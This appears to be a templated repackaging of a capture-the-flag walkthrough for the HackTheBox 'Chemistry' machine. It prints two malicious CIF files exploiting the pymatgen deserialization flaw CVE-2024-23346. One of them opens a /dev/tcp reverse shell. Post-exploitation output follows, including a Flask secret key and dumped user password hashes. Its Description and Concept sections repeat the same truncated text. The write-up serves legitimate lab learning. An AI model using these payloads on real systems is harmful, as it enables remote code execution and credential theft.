# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5576E70FDA47AD3D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Chemistry/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Chemistry/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon port scan: 22/tcp ssh 5000/tcp upnp Server: Werkzeug/3.0.3 Python/3.9.5 We can register into the account and we find a upload page for us. And we have known the uploaded file is a cif file, and the server is powered by python, then we can search them and find some interesting vunlers. CVE-2024-23346: Arbitrary Code Execution in Pymatgen via Insecure Deserialization https://ethicalhacking.uk/cve-2024-23346-arbitrary-code-execution-in-pymatgen-via-insecure/#gsc.tab=0 It seems be a RCE for us to exploit it. And the page of github has given us the poc to check this vulner https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f Then we get the shell as app. And we can find another user rosa:x:1000:1000:rosa:/home/rosa:/bin/bash Maybe we can use this secret_key to switch to her account.But very sad, we can not directly switch. Then we can get the valid cred

## Concept

1,Recon port scan: 22/tcp ssh 5000/tcp upnp Server: Werkzeug/3.0.3 Python/3.9.5 We can register into the account and we find a upload page for us. And we have known the uploaded file is a cif file, and the server is powered by python, then we can search them and find some interesting vunlers. CVE-2024-23346: Arbitrary Code Execution in Pymatgen via Insecure Deserialization https://ethicalhacking.uk/cve-2024-23346-arbitrary-code-execution-in-pymatgen-via-insecure/#gsc.tab=0 It seems be a RCE for us to exploit it. And the page of github has given us the poc to check this vulner https://github.com/materialsproject/pymatgen/security/advisories/GHSA-vgv8-5cpj-qj2f Then we get the shell as app. And we can find another user rosa:x:1000:1000:rosa:/home/rosa:/bin/bash Maybe we can use this secret_key to switch to her account.But very sad, we can not directly switch. Then we can get the valid cred

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

ffuf, dirb, curl, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
data_5yOhtAoR
_audit_creation_date            2018-06-08
_audit_creation_method          "Pymatgen CIF Parser Arbitrary Code Execution Exploit"

loop_
_parent_propagation_vector.id
_parent_propagation_vector.kxkykz
k1 [0 0 0]

_space_group_magn.transform_BNS_Pp_abc  'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("touch pwned");0,0,0'

_space_group_magn.number_BNS  62.448
_space_group_magn.name_BNS  "P  n'  m  a'  "

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
data_5yOhtAoR
_audit_creation_date            2018-06-08
_audit_creation_method          "Pymatgen CIF Parser Arbitrary Code Execution Exploit"

loop_
_parent_propagation_vector.id
_parent_propagation_vector.kxkykz
k1 [0 0 0]

_space_group_magn.transform_BNS_Pp_abc  'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("/bin/bash -c '/bin/sh -i >& /dev/tcp/{target_ip}/443 0>&1'");0,0,0'

_space_group_magn.number_BNS  62.448
_space_group_magn.name_BNS  "P  n'  m  a'  "

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
app = Flask(__name__)
app.config['SECRET_KEY'] = 'MyS3cretCh3mistry4PP'
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///database.db'
app.config['UPLOAD_FOLDER'] = 'uploads/'
app.config['ALLOWED_EXTENSIONS'] = {'cif'}

db = SQLAlchemy(app)
login_manager = LoginManager(app)
login_manager.login_view = 'login

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
sqlite3 database.db

select * from user;
1|admin|2861debaf8d99436a10ed6f75a252abf
2|app|197865e46b878d9e74a0346b6d59886a
3|rosa|63ed86ee9f624c7b14f1d4f43dc251a5

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** sudo -l
[sudo] password for rosa: 
Sorry, user rosa may not run sudo on chemistry.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
netstat -ntlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 0.0.0.0:5000            0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -                   
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Chemistry/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Chemistry/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
